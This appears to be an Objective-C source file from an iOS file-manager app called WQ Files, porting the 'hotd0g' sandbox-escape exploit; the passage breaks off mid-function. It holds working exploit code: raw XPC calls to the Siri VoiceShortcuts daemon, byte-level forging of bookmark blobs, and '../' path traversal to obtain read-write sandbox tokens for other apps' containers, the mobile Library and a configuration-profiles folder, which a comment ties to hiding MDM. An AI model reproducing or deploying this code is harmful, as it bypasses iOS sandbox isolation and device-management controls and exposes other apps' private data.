//
//  WQHotdog.m
//  WQ Files
//
//  hotd0g by Simon Münch (lostfnm), https://github.com/lostfnm/hotd0g,
//  GPL-3.0-or-later. See WQHotdog.h for what the bug is.
//
//  Ported from the public proof of concept, trimmed to the capability WQ
//  Files needs: turn a path into a consumed sandbox-extension handle, and
//  list a folder after granting it. The bookmark surgery (the hard,
//  byte-exact part) is kept faithfully.
//
//  Enhancements over the first port, adapted from iOSVNNews/M7C10
//  (WQHotd0gBridge.m, GPL-3.0-or-later) and rooootdev/blobswap:
//    - the PhotosFileProvider traversal also reaches /private/var/mobile and
//      /private/var/mobile/Library, so Library paths no longer depend on the
//      slow LocalStorage inode walk;
//    - a failed VoiceShortcuts connection is retried and reported (XPC 4097);
//      no Siri entitlement is used or required;
//    - carrier discovery accepts the Mobile Documents bookmark itself, a
//      shared "File Provider Storage" folder, and the saved picker result;
//    - wq_hotdog_list_dir lets the container parents be listed directly,
//      which replaces the multi-hour inode scan on iOS 18.
//
//  Grant acquisition follows hotd0g_wq.py: hotd0g first (preferring a
//  read-write token), then worse_query as the fallback; the access route
//  preference can still force worse_query only.
//

#import "WQHotdog.h"
#import "WQAccess.h"           // wq_log
#import "WQAccessSafety.h"     // WQSiriClientBundleID
#import "WQLocalization.h"
#import <objc/message.h>
#import <TargetConditionals.h>
#import <dlfcn.h>
#import <dirent.h>
#import <errno.h>
#import <fcntl.h>
#import <string.h>
#import <sys/stat.h>
#import <libkern/OSByteOrder.h>
#import <unistd.h>

// The Siri Shortcuts service (com.apple.siri.VoiceShortcuts.xpc) is spoken to
// with the raw NSXPC wire protocol, the same way hotd0g_mg_web.py does it: a
// libxpc mach connection carrying a dictionary whose "root" is a self-encoded
// "bplist17" payload — [selector, type signature, arguments] — and whose
// reply comes back the same way as [reply, replySignature, [arguments...]].
// No NSXPCConnection (whose initializer is marked unavailable on iOS) and no
// VoiceShortcuts framework are needed for the wire format; the daemon's reply
// to resolveBookmarkData:completion: carries three arguments (a
// FPSandboxingURLWrapper dictionary, an NSData and an NSError), so the request
// must name the exact reply signature or the daemon answers INTERRUPTED.
//
// Wire constants (from hotd0g_mg_web.py):
//   service    com.apple.siri.VoiceShortcuts.xpc
//   selector   resolveBookmarkData:completion:
//   typesig    v32@0:8@16@?24
//   replysig   v32@?0@"FPSandboxingURLWrapper"8@"NSData"16@"NSError"24
//   args       [bookmark bytes, nil]
//   XPC dict   "f" = 33, "root" = bplist17, "proxynum" = 1,
//              "replysig" = reply signature, "sequence" = increasing counter
//
// The wrapper's token is the "NSURLScope" key (other keys: "promiseScope",
// "originalDocumentURLWrapper" → "NSURLScope"); the path is in "NSURL" →
// "NS.relative" ("file:///...").

#pragma mark - state

static NSRecursiveLock *wq_hd_lock(void)
{
    static NSRecursiveLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = [NSRecursiveLock new]; });
    return lock;
}

static NSString *gHDStatus = @"not probed yet";
static CFAbsoluteTime gHDLastConnectFailure;
static CFAbsoluteTime gHDLastCarrierAttempt;
static BOOL gHDConnected;
// Bumped by wq_hotdog_reset. A connection attempt publishes what it found
// only if this is unchanged since it began (review Dec 19), so a probe that
// was running when the route changed can't install a connection or a
// failure afterwards. Guarded by wq_hd_lock.
static uint64_t gHDConnectGeneration;
// Why the last attempt failed, for callers that waited for it.
static NSString *gHDLastConnectDetail;
// The service answered the connection test (resolving a bookmark to WQ Files'
// own temp folder) with EPERM. Seen on iOS 15.8.8 after many grants across
// launches: it then refuses everything until it is restarted (a device
// restart does that); a fresh WQ Files launch doesn't help.
static BOOL gHDServiceRefused;
// Why siriactionsd refuses WQ Files, when the signature is the reason (see
// wq_hd_identity_check); nil when it isn't, or not checked yet.
static NSString *gHDIdentityProblem;
static BOOL gHDCarrierSearched;
// The last full carrier search ran to the end and found none; cleared when
// a carrier is installed and on reset.
static BOOL gHDCarrierSearchFailed;
static NSData *gCarrierBM;
static NSString *gCarrierBlob;
static NSMutableDictionary<NSString *, NSNumber *> *gHDFailedPaths;

// A short negative cache: a folder that just failed is retried after a few
// seconds (a picker result, a cold daemon). It must not retry 200 containers
// per scan while the signature or carrier is broken.
static const NSTimeInterval kWQHDFailureRetry __attribute__((unused)) = 6.0;
static const NSTimeInterval kWQHDConnectRetry __attribute__((unused)) = 5.0;
// The automatic carrier search (bookmarks of several folders and one XPC
// call) finds nothing on a device without iCloud Drive, however often it is
// asked. The folder retry above made it run every few seconds of activity.
static const NSTimeInterval kWQHDCarrierSearchRetry __attribute__((unused)) = 300.0;

#if TARGET_OS_IPHONE && !TARGET_OS_SIMULATOR
static void wq_hd_set_status(NSString *status)
{
    NSRecursiveLock *lock = wq_hd_lock();
    [lock lock];
    gHDStatus = [status copy] ?: @"unknown";
    [lock unlock];
}
#endif

NSString *wq_hotdog_status(void)
{
    NSRecursiveLock *lock = wq_hd_lock();
    [lock lock];
    NSString *status = [gHDStatus copy] ?: @"unknown";
    [lock unlock];
    return status;
}

#if TARGET_OS_IPHONE && !TARGET_OS_SIMULATOR
static BOOL wq_hd_path_recently_failed(NSString *path)
{
    NSRecursiveLock *lock = wq_hd_lock();
    [lock lock];
    NSNumber *at = gHDFailedPaths[path];
    BOOL recent = at && CFAbsoluteTimeGetCurrent() - at.doubleValue < kWQHDFailureRetry;
    [lock unlock];
    return recent;
}

static void wq_hd_note_failure(NSString *path)
{
    NSRecursiveLock *lock = wq_hd_lock();
    [lock lock];
    if (!gHDFailedPaths) gHDFailedPaths = [NSMutableDictionary new];
    if (gHDFailedPaths.count > 2048) [gHDFailedPaths removeAllObjects];
    gHDFailedPaths[path] = @(CFAbsoluteTimeGetCurrent());
    [lock unlock];
}

#endif

static void wq_hd_clear_failures(void)
{
    NSRecursiveLock *lock = wq_hd_lock();
    [lock lock];
    [gHDFailedPaths removeAllObjects];
    gHDLastConnectFailure = 0;
    gHDLastCarrierAttempt = 0;
    [lock unlock];
}

#pragma mark - one connection attempt at a time

// Concurrent health checks, listings and grants each used to probe the
// service on their own: two successes left two live connections, and a late
// failure marked hotd0g disconnected after another caller had connected
// (review Dec 19). Now one attempt runs and the others wait for its result.
// The gate is held only to start and finish an attempt, never during the
// XPC wait itself, and never while wq_hd_lock is held.
static BOOL gHDConnecting;   // guarded by the gate

static NSCondition *wq_hd_connect_gate(void)
{
    static NSCondition *gate;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ gate = [NSCondition new]; });
    return gate;
}

static __attribute__((unused)) uint64_t wq_hd_generation(void)
{
    NSRecursiveLock *lock = wq_hd_lock();
    [lock lock];
    uint64_t generation = gHDConnectGeneration;
    [lock unlock];
    return generation;
}

// `settled` says what is already known: 1 connected, 0 failed recently (no
// new attempt yet), -1 neither. It is asked again after waiting for the
// attempt in flight, so a waiter takes that attempt's result.
static __attribute__((unused)) BOOL wq_hd_connect_single(int (^settled)(void), BOOL (^attempt)(void))
{
    NSCondition *gate = wq_hd_connect_gate();
    [gate lock];
    while (gHDConnecting) [gate wait];
    int known = settled();
    if (known >= 0) {
        [gate unlock];
        return known == 1;
    }
    gHDConnecting = YES;
    [gate unlock];
    BOOL ok = NO;
    @try {
        ok = attempt();
    } @finally {
        [gate lock];
        gHDConnecting = NO;
        [gate broadcast];
        [gate unlock];
    }
    return ok;
}

// Takes the current connection out (called with wq_hd_lock held) and closes
// it (called without). Device code only; no-ops on the Mac.
static void *wq_hd_take_connection(void);
static void wq_hd_close_connection(void *connection);

#pragma mark - sandbox extension primitives (resolved like worse_query does)

#if TARGET_OS_IPHONE && !TARGET_OS_SIMULATOR
static int64_t wq_hd_consume(const char *token)
{
    typedef int64_t (*consume_fn)(const char *);
    static consume_fn consume;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ consume = (consume_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_consume"); });
    return consume ? consume(token) : -1;
}

static void wq_hd_release(int64_t handle)
{
    typedef int (*release_fn)(int64_t);
    static release_fn release;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ release = (release_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_release"); });
    if (release && handle >= 0) release(handle);
}

// The extra extensions a reply carries were consumed and never released.
// The kernel limits how many extensions a process holds, and WQAccess keeps
// its own grants under that (192); these weren't counted, so with them on
// every reply (iOS 15.8.8) grants started failing after a few hundred
// folders. Keep the most recent ones and release the oldest.
static void wq_hd_hold_extra(int64_t handle, NSString *kind)
{
    if (handle < 0) return;
    static NSMutableArray<NSNumber *> *held;
    static NSUInteger seen;
    static NSLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ held = [NSMutableArray new]; lock = [NSLock new]; });
    [lock lock];
    if (seen++ == 0) wq_log(@"hotdog: replies carry an extra %@ extension; keeping at most 32 of them", kind);
    [held addObject:@(handle)];
    NSMutableArray<NSNumber *> *old = [NSMutableArray new];
    while (held.count > 32) { [old addObject:held.firstObject]; [held removeObjectAtIndex:0]; }
    [lock unlock];
    for (NSNumber *h in old) wq_hd_release(h.longLongValue);
}

static int64_t wq_hd_consume_scope(NSData *scope)
{
    if (!scope.length) return -1;
    NSMutableData *z = [scope mutableCopy];
    char nul = 0;
    [z appendBytes:&nul length:1];
    return wq_hd_consume((const char *)z.bytes);
}

// hotd0g_wq.py token_class(): a sandbox extension token names its class as
// "com.apple.app-sandbox.read-write" (or just ".read"). Prefer a read-write
// token where one route offers it, keeping a read-only token as a fallback.
static BOOL wq_hd_scope_read_write(NSData *scope)
{
    if (scope.length < 32) return NO;
    static const char marker[] = "com.apple.app-sandbox.read-write";
    size_t markerLength = sizeof(marker) - 1;
    const char *token = (const char *)scope.bytes;
    size_t length = strnlen(token, scope.length);
    if (length < markerLength) return NO;
    for (size_t i = 0; i + markerLength <= length; i++) {
        if (memcmp(token + i, marker, markerLength) == 0) return YES;
    }
    return NO;
}

#endif

#if TARGET_OS_IPHONE && !TARGET_OS_SIMULATOR
// A path is usable after a token when it can be opened or listed. The daemon
// may answer with a parent (a "../" traversal), so compare by trying the
// request, not by trusting the reply's URL spelling.
static BOOL wq_hd_openable(NSString *path)
{
    const char *p = path.fileSystemRepresentation;
    if (!p) return NO;
    DIR *d = opendir(p);
    if (d) { closedir(d); return YES; }
    int fd = open(p, O_RDONLY | O_CLOEXEC | O_NONBLOCK);
    if (fd >= 0) { close(fd); return YES; }
    return NO;
}
#endif

#pragma mark - routes

static NSString *const kContainersRoot = @"/private/var/mobile/Containers";
static NSString *const kMediaRoot = @"/private/var/mobile/Media";
static NSString *const kLibraryRoot = @"/private/var/mobile/Library";
static NSString *const kMobileRoot = @"/private/var/mobile";
static NSString *const kSystemContainersRoot = @"/private/var/containers";
// The one system-group folder hotd0g's plain bookmark route reaches (as in
// hotd0g_wq.py's _HOT_GRANT_ROOTS).
static NSString *const kConfigurationProfilesRoot = @"/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.configurationprofiles";
static NSString *const kPhotosProvider = @"com.apple.mobileslideshow.PhotosFileProvider";
static NSString *const kLocalStorageProvider = @"com.apple.FileProvider.LocalStorage";

static NSString *wq_hd_norm(NSString *path)
{
    // Standardize first, then add /private. On some releases
    // -stringByStandardizingPath returns the /var/... spelling; prefixing first
    // would then leave "/private/var/..." as "/var/..." (or vice versa), and
    // every supported-path test would fail silently. WQAccess's wq_norm uses
    // the same order for the same reason.
    NSString *p = (path ?: @"").stringByStandardizingPath;
    if ([p hasPrefix:@"/var/"]) p = [@"/private" stringByAppendingString:p];
    return p;
}

static BOOL wq_hd_under(NSString *path, NSString *root)
{
    return [path isEqualToString:root] || [path hasPrefix:[root stringByAppendingString:@"/"]];
}

BOOL wq_hotdog_supports(NSString *path)
{
    NSString *canonical = wq_hd_norm(path);
    BOOL supported = [canonical isEqualToString:kMobileRoot] ||
                     wq_hd_under(canonical, kContainersRoot) ||
                     wq_hd_under(canonical, kMediaRoot) ||
                     wq_hd_under(canonical, kLibraryRoot) ||
                     wq_hd_under(canonical, kConfigurationProfilesRoot);
    // A path under mobile that normalization turned into an unsupported
    // spelling is exactly the bug that made hotd0g skip silently on iOS 18.
    if (!supported && ([canonical hasPrefix:@"/private/var/mobile"] || [canonical hasPrefix:@"/var/mobile"] ||
                       [canonical hasPrefix:@"/private/var/containers"]))
        wq_log(@"hotdog: %@ (canonical %@) is outside the reachable roots", path, canonical);
    return supported;
}

// PhotosFileProvider's own tree sits under the mobile Containers area.
// Climbing out with "../" reaches Containers (4), the mobile home (5), Media
// (5, then into Media) and Library (5, then into Library). The system
// containers tree at /private/var/containers (where the ConfigurationProfiles
// system group lives) needs six levels up; hotd0g_wq.py's _photos_item covers
// it too, and without it Hide MDM fell back to a read-only plain-bookmark token.
static __attribute__((unused)) NSString *wq_hd_photos_item(NSString *canonical)
{
    if ([canonical isEqualToString:kMobileRoot]) return @"../../../../..";
    if ([canonical isEqualToString:kMediaRoot]) return @"../../../../../Media";
    if ([canonical hasPrefix:[kMediaRoot stringByAppendingString:@"/"]])
        return [@"../../../../../Media" stringByAppendingString:[canonical substringFromIndex:kMediaRoot.length]];
    if ([canonical isEqualToString:kLibraryRoot]) return @"../../../../../Library";
    if ([canonical hasPrefix:[kLibraryRoot stringByAppendingString:@"/"]])
        return [@"../../../../../Library" stringByAppendingString:[canonical substringFromIndex:kLibraryRoot.length]];
    if ([canonical isEqualToString:kContainersRoot]) return @"../../../..";
    if ([canonical hasPrefix:[kContainersRoot stringByAppendingString:@"/"]])
        return [@"../../../../" stringByAppendingString:[canonical substringFromIndex:kContainersRoot.length + 1]];
    if ([canonical isEqualToString:kSystemContainersRoot]) return @"../../../../../../containers";
    if ([canonical hasPrefix:[kSystemContainersRoot stringByAppendingString:@"/"]])
        return [@"../../../../../../containers/" stringByAppendingString:
                [canonical substringFromIndex:kSystemContainersRoot.length + 1]];
    return nil;
}

// Directory children as full paths. Kept separate so the host fixtures can
// check that a listing is never returned as bare names (the bug that made
// every app-container grant fail with "no token" on iOS 18.5).
// The entries of an open folder, without "." and "..". Names are converted
// as wq_list_each does; one that can't be (not valid UTF-8) is counted in
// *skipped, not dropped without a word (review Dec 19). A readdir error is
// reported in *readError instead of looking like the end of the folder.
static __attribute__((unused)) NSArray<NSString *> *wq_hd_read_names(DIR *dir, NSUInteger *skipped, int *readError)
{
    NSMutableArray<NSString *> *names = [NSMutableArray array];
    NSFileManager *fm = NSFileManager.defaultManager;
    *skipped = 0;
    *readError = 0;
    for (;;) {
        errno = 0;
        struct dirent *entry = readdir(dir);
        if (!entry) { *readError = errno; break; }
        if ((entry->d_namlen == 1 && entry->d_name[0] == '.') ||
            (entry->d_namlen == 2 && entry->d_name[0] == '.' && entry->d_name[1] == '.')) continue;
        NSString *name = [fm stringWithFileSystemRepresentation:entry->d_name length:entry->d_namlen];
        if (name.length) [names addObject:name];
        else (*skipped)++;
    }
    return names;
}

static __attribute__((unused)) NSArray<NSString *> *wq_hd_child_paths(NSString *dir, NSArray<NSString *> *names)
{
    NSMutableArray<NSString *> *children = [NSMutableArray arrayWithCapacity:names.count];
    for (NSString *name in names) {
        if (!name.length) continue;
        [children addObject:[dir stringByAppendingPathComponent:name]];
    }
    [children sortUsingSelector:@selector(compare:)];
    return children;
}

#pragma mark - bookmark blob surgery

// A bookmark (NSURL bookmark data) is a header, a body of length-typed records,
// and a table of contents mapping keys to record offsets. We read one key's
// record (the FileProvider identifier, key 0x2070) and rebuild the blob with
// that one record replaced, preserving every other record and the TOC chain.

static uint32_t wq_bm_read32(NSData *d, NSUInteger off, BOOL *ok)
{
    if (off + 4 > d.length) { *ok = NO; return 0; }
    uint32_t v = 0;
    [d getBytes:&v range:NSMakeRange(off, 4)];
    return OSSwapLittleToHostInt32(v);
}

// Record offset for a TOC key, or UINT32_MAX. Walks the whole TOC chain.
static uint32_t wq_bm_key_offset(NSData *bm, NSUInteger hdr, uint32_t key)
{
    BOOL ok = YES;
    uint32_t tocOff = wq_bm_read32(bm, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t next = wq_bm_read32(bm, t + 12, &ok);
        uint32_t count = wq_bm_read32(bm, t + 16, &ok);
        if (!ok || count > 256) break;
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = wq_bm_read32(bm, e, &ok);
            uint32_t o = wq_bm_read32(bm, e + 4, &ok);
            if (!ok) break;
            if (k == key) return o;
        }
        tocOff = next;
    }
    return UINT32_MAX;
}

// Appends one record, 4-byte aligned, and returns its new offset (from hdr).
static uint32_t wq_bm_append(NSMutableData *body, uint32_t type, const void *data, uint32_t len)
{
    while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
    uint32_t off = (uint32_t)body.length;
    uint32_t l = OSSwapHostToLittleInt32(len), t = OSSwapHostToLittleInt32(type);
    [body appendBytes:&l length:4];
    [body appendBytes:&t length:4];
    if (len) [body appendBytes:data length:len];
    while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
    return off;
}

// Re-emits the record at oldOff into body, following array records (0x0601)
// which hold child offsets, and substituting the one leaf we are replacing.
static uint32_t wq_bm_emit(NSData *src, NSUInteger hdr, uint32_t oldOff,
                           NSMutableData *body, NSMutableDictionary *memo,
                           uint32_t leafOldOff, NSData *leaf, uint32_t leafType, BOOL *bad)
{
    if (*bad) return 0;
    if (oldOff == leafOldOff && leaf)
        return wq_bm_append(body, leafType, leaf.bytes, (uint32_t)leaf.length);
    NSNumber *seen = memo[@(oldOff)];
    // An array that names itself or one it sits in (a damaged saved
    // bookmark) would recurse until the stack ran out, on every grant.
    if ((id)seen == (id)kCFNull) { *bad = YES; return 0; }
    if (seen) return seen.unsignedIntValue;

    BOOL ok = YES;
    NSUInteger base = hdr + oldOff;
    uint32_t len = wq_bm_read32(src, base, &ok);
    uint32_t type = wq_bm_read32(src, base + 4, &ok);
    if (!ok || base + 8 + len > src.length) { *bad = YES; return 0; }

    uint32_t newOff;
    if (type == 0x0601) {
        memo[@(oldOff)] = (id)kCFNull;   // being emitted
        NSMutableArray *children = [NSMutableArray array];
        for (uint32_t i = 0; i + 4 <= len; i += 4) {
            uint32_t c = wq_bm_read32(src, base + 8 + i, &ok);
            if (!ok) { *bad = YES; return 0; }
            [children addObject:@(wq_bm_emit(src, hdr, c, body, memo, leafOldOff, leaf, leafType, bad))];
            if (*bad) return 0;
        }
        NSMutableData *offs = [NSMutableData data];
        for (NSNumber *n in children) {
            uint32_t v = OSSwapHostToLittleInt32(n.unsignedIntValue);
            [offs appendBytes:&v length:4];
        }
        newOff = wq_bm_append(body, 0x0601, offs.bytes, (uint32_t)offs.length);
    } else {
        newOff = wq_bm_append(body, type, (const uint8_t *)src.bytes + base + 8, len);
    }
    memo[@(oldOff)] = @(newOff);
    return newOff;
}

// Raw bytes of the record a TOC key points at. Nil when the key is absent.
static NSData *wq_bm_record(NSData *bm, uint32_t key)
{
    BOOL ok = YES;
    uint32_t hdr = wq_bm_read32(bm, 12, &ok);
    if (!ok) return nil;
    uint32_t off = wq_bm_key_offset(bm, hdr, key);
    if (off == UINT32_MAX) return nil;
    NSUInteger base = hdr + off;
    uint32_t len = wq_bm_read32(bm, base, &ok);
    if (!ok || base + 8 + len > bm.length) return nil;
    return [bm subdataWithRange:NSMakeRange(base + 8, len)];
}

// Full rebuild replacing ONE TOC key's record wholesale (new bytes and type).
// A key the bookmark doesn't carry yet is inserted into the first TOC, as
// hotd0g_wq.py's _bm_rebuild_with_key does: the synthetic carrier fallback
// gives an ordinary bookmark (no FileProvider identifier) key 0x2070.
static __attribute__((unused)) NSData *wq_bm_rebuild(NSData *src, uint32_t key, NSData *newRec, uint32_t newType)
{
    BOOL ok = YES;
    uint32_t hdr = wq_bm_read32(src, 12, &ok);
    if (!ok || hdr < 16 || hdr > src.length) return nil;
    if (!newRec) return nil;
    uint32_t targetOff = wq_bm_key_offset(src, hdr, key);
    BOOL insert = (targetOff == UINT32_MAX);

    NSMutableArray *tocIDs = [NSMutableArray array], *tocEntries = [NSMutableArray array];
    uint32_t tocOff = wq_bm_read32(src, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t tid = wq_bm_read32(src, t + 8, &ok), next = wq_bm_read32(src, t + 12, &ok);
        uint32_t count = wq_bm_read32(src, t + 16, &ok);
        if (!ok || count > 256) return nil;
        NSMutableArray *ents = [NSMutableArray array];
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = wq_bm_read32(src, e, &ok), o = wq_bm_read32(src, e + 4, &ok);
            if (!ok) return nil;
            [ents addObject:@[@(k), @(o)]];
        }
        [tocIDs addObject:@(tid)];
        [tocEntries addObject:ents];
        tocOff = next;
    }
    if (!tocIDs.count) return nil;
    if (insert) {
        NSMutableArray *first = tocEntries.firstObject;
        if (first.count >= 256) return nil;
        [first addObject:@[@(key), @(UINT32_MAX)]];
    }

    NSMutableData *body = [NSMutableData data];
    uint32_t zero = 0;
    [body appendBytes:&zero length:4];       // offset 0 reserved for the first-TOC pointer
    NSMutableDictionary *memo = [NSMutableDictionary dictionary];
    BOOL bad = NO;
    NSMutableArray *newEntries = [NSMutableArray array];
    for (NSArray *ents in tocEntries) {
        NSMutableArray *ne = [NSMutableArray array];
        for (NSArray *kv in ents) {
            uint32_t o = [kv[1] unsignedIntValue];
            uint32_t n;
            if (o == UINT32_MAX) {
                n = wq_bm_append(body, newType, newRec.bytes, (uint32_t)newRec.length);
            } else {
                n = wq_bm_emit(src, hdr, o, body, memo, targetOff, newRec, newType, &bad);
                if (bad) return nil;
            }
            [ne addObject:@[kv[0], @(n)]];
        }
        [newEntries addObject:ne];
    }

    NSMutableArray *tocOffsets = [NSMutableArray array];
    for (NSUInteger i = 0; i < newEntries.count; i++) {
        while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
        [tocOffsets addObject:@(body.length)];
        NSArray *ne = newEntries[i];
        uint32_t count = (uint32_t)ne.count, size = 20 + count * 12 - 8;
        uint32_t magic = 0xfffffffe, tid = [tocIDs[i] unsignedIntValue], next = 0, v;
        v = OSSwapHostToLittleInt32(size);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(magic); [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(tid);   [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(next);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(count); [body appendBytes:&v length:4];
        for (NSArray *kv in ne) {
            v = OSSwapHostToLittleInt32([kv[0] unsignedIntValue]); [body appendBytes:&v length:4];
            v = OSSwapHostToLittleInt32([kv[1] unsignedIntValue]); [body appendBytes:&v length:4];
            v = 0; [body appendBytes:&v length:4];
        }
    }
    for (NSUInteger i = 0; i + 1 < tocOffsets.count; i++) {
        uint32_t nextOff = OSSwapHostToLittleInt32([tocOffsets[i + 1] unsignedIntValue]);
        [body replaceBytesInRange:NSMakeRange([tocOffsets[i] unsignedIntValue] + 12, 4) withBytes:&nextOff length:4];
    }
    uint32_t firstTOC = OSSwapHostToLittleInt32([tocOffsets[0] unsignedIntValue]);
    [body replaceBytesInRange:NSMakeRange(0, 4) withBytes:&firstTOC length:4];

    NSMutableData *out = [NSMutableData dataWithBytes:src.bytes length:hdr];
    [out appendData:body];
    uint32_t total = OSSwapHostToLittleInt32((uint32_t)out.length);
    [out replaceBytesInRange:NSMakeRange(4, 4) withBytes:&total length:4];
    return out;
}

// The same bookmark without its sandbox extensions (keys 0xf080 read-write,
// 0xf081 read-only). On iOS 16, siriactionsd consumes the extension in every
// bookmark it resolves and never releases it: after about 240 the kernel logs
// "exhausted sandbox memory capacity; may be leaking extensions" and the
// daemon refuses everything until it restarts. Our carrier (WQ Files' own
// Documents) and the probe (our tmp) carry one; the daemon needs neither to
// resolve a FileProvider item or to answer. Unchanged when there is none.
static __attribute__((unused)) NSData *wq_bm_without_extensions(NSData *src)
{
    BOOL ok = YES;
    uint32_t hdr = wq_bm_read32(src, 12, &ok);
    if (!ok || hdr < 16 || hdr > src.length) return src;
    if (wq_bm_key_offset(src, hdr, 0xf080) == UINT32_MAX && wq_bm_key_offset(src, hdr, 0xf081) == UINT32_MAX) return src;
    NSMutableArray *tocIDs = [NSMutableArray array], *tocEntries = [NSMutableArray array];
    uint32_t tocOff = wq_bm_read32(src, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t tid = wq_bm_read32(src, t + 8, &ok), next = wq_bm_read32(src, t + 12, &ok);
        uint32_t count = wq_bm_read32(src, t + 16, &ok);
        if (!ok || count > 256) return src;
        NSMutableArray *ents = [NSMutableArray array];
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = wq_bm_read32(src, e, &ok), o = wq_bm_read32(src, e + 4, &ok);
            if (!ok) return src;
            if (k == 0xf080 || k == 0xf081) continue;
            [ents addObject:@[@(k), @(o)]];
        }
        [tocIDs addObject:@(tid)];
        [tocEntries addObject:ents];
        tocOff = next;
    }
    if (!tocIDs.count) return src;
    NSMutableData *body = [NSMutableData data];
    uint32_t zero = 0;
    [body appendBytes:&zero length:4];
    NSMutableDictionary *memo = [NSMutableDictionary dictionary];
    BOOL bad = NO;
    NSMutableArray *newEntries = [NSMutableArray array];
    for (NSArray *ents in tocEntries) {
        NSMutableArray *ne = [NSMutableArray array];
        for (NSArray *kv in ents) {
            uint32_t n = wq_bm_emit(src, hdr, [kv[1] unsignedIntValue], body, memo, UINT32_MAX, nil, 0, &bad);
            if (bad) return src;
            [ne addObject:@[kv[0], @(n)]];
        }
        [newEntries addObject:ne];
    }
    NSMutableArray *tocOffsets = [NSMutableArray array];
    for (NSUInteger i = 0; i < newEntries.count; i++) {
        while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
        [tocOffsets addObject:@(body.length)];
        NSArray *ne = newEntries[i];
        uint32_t count = (uint32_t)ne.count, size = 20 + count * 12 - 8;
        uint32_t magic = 0xfffffffe, tid = [tocIDs[i] unsignedIntValue], next = 0, v;
        v = OSSwapHostToLittleInt32(size);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(magic); [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(tid);   [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(next);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(count); [body appendBytes:&v length:4];
        for (NSArray *kv in ne) {
            v = OSSwapHostToLittleInt32([kv[0] unsignedIntValue]); [body appendBytes:&v length:4];
            v = OSSwapHostToLittleInt32([kv[1] unsignedIntValue]); [body appendBytes:&v length:4];
            v = 0; [body appendBytes:&v length:4];
        }
    }
    for (NSUInteger i = 0; i + 1 < tocOffsets.count; i++) {
        uint32_t nextOff = OSSwapHostToLittleInt32([tocOffsets[i + 1] unsignedIntValue]);
        [body replaceBytesInRange:NSMakeRange([tocOffsets[i] unsignedIntValue] + 12, 4) withBytes:&nextOff length:4];
    }
    uint32_t firstTOC = OSSwapHostToLittleInt32([tocOffsets[0] unsignedIntValue]);
    [body replaceBytesInRange:NSMakeRange(0, 4) withBytes:&firstTOC length:4];
    NSMutableData *out = [NSMutableData dataWithBytes:src.bytes length:hdr];
    [out appendData:body];
    uint32_t total = OSSwapHostToLittleInt32((uint32_t)out.length);
    [out replaceBytesInRange:NSMakeRange(4, 4) withBytes:&total length:4];
    return out;
}

// What the daemon is sent: folder requests without extensions
// (WQHotdogKeepExtensions=1 keeps them, for tests); iOS 16.4.1, 17.3.1 and
// 18.5 leak every one they get. The startup probe (a bookmark of our tmp)
// keeps its own on every version: on 17.3.1 siriactionsd reads through it
// and refuses without ("deny(1) file-read-data .../tmp", EPERM), and an
// EPERM here must only ever mean a stuck service. One per launch.
static __attribute__((unused)) NSData *wq_hd_outgoing_bookmark(NSData *bm, BOOL probe)
{
    static BOOL keep;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        keep = [NSUserDefaults.standardUserDefaults boolForKey:@"WQHotdogKeepExtensions"];
    });
    if (keep || probe) return bm;
    NSData *stripped = wq_bm_without_extensions(bm);
    static dispatch_once_t logged;
    if (stripped.length != bm.length)
        dispatch_once(&logged, ^{ wq_log(@"hotdog: sending bookmarks without their sandbox extension (%lu -> %lu bytes), so siriactionsd has none to leak", (unsigned long)bm.length, (unsigned long)stripped.length); });
    return stripped;
}

#pragma mark - the carrier bookmark

// A real FileProvider bookmark supplies the opaque prefix the daemon expects.
// The vulnerable resolve path does not recheck it against the replacement
// provider/domain/item, so a bookmark from LocalStorage ("On My iPhone") is
// just as usable as one from CloudDocs.
static NSString *const kWQHotdogCarrierPref = @"WQHotdogCarrierBookmark.v1";

// The blob is base64 and may itself contain "/", so split at the provider
// ("/com.") instead of taking the second "/"-separated component.
static BOOL wq_hd_parse_fp_blob(NSString *fpid, NSString **outBlob)
{
    if (![fpid isKindOfClass:NSString.class] || ![fpid hasPrefix:@"fp:/"]) return NO;
    NSRange provider = [fpid rangeOfString:@"/com." options:0 range:NSMakeRange(4, fpid.length - 4)];
    if (provider.location != NSNotFound && provider.location > 4) {
        NSString *blob = [fpid substringWithRange:NSMakeRange(4, provider.location - 4)];
        if (blob.length) { if (outBlob) *outBlob = blob; return YES; }
    }
    NSArray<NSString *> *parts = [fpid componentsSeparatedByString:@"/"];
    if (parts.count >= 4 && [parts[1] length]) {
        if (outBlob) *outBlob = parts[1];
        return YES;
    }
    return NO;
}

// Validate and split a bookmark's FileProvider identifier (key 0x2070).
static BOOL wq_hd_carrier_from_bookmark(NSData *b, NSData **outBM, NSString **outBlob)
{
    if (!b.length) return NO;
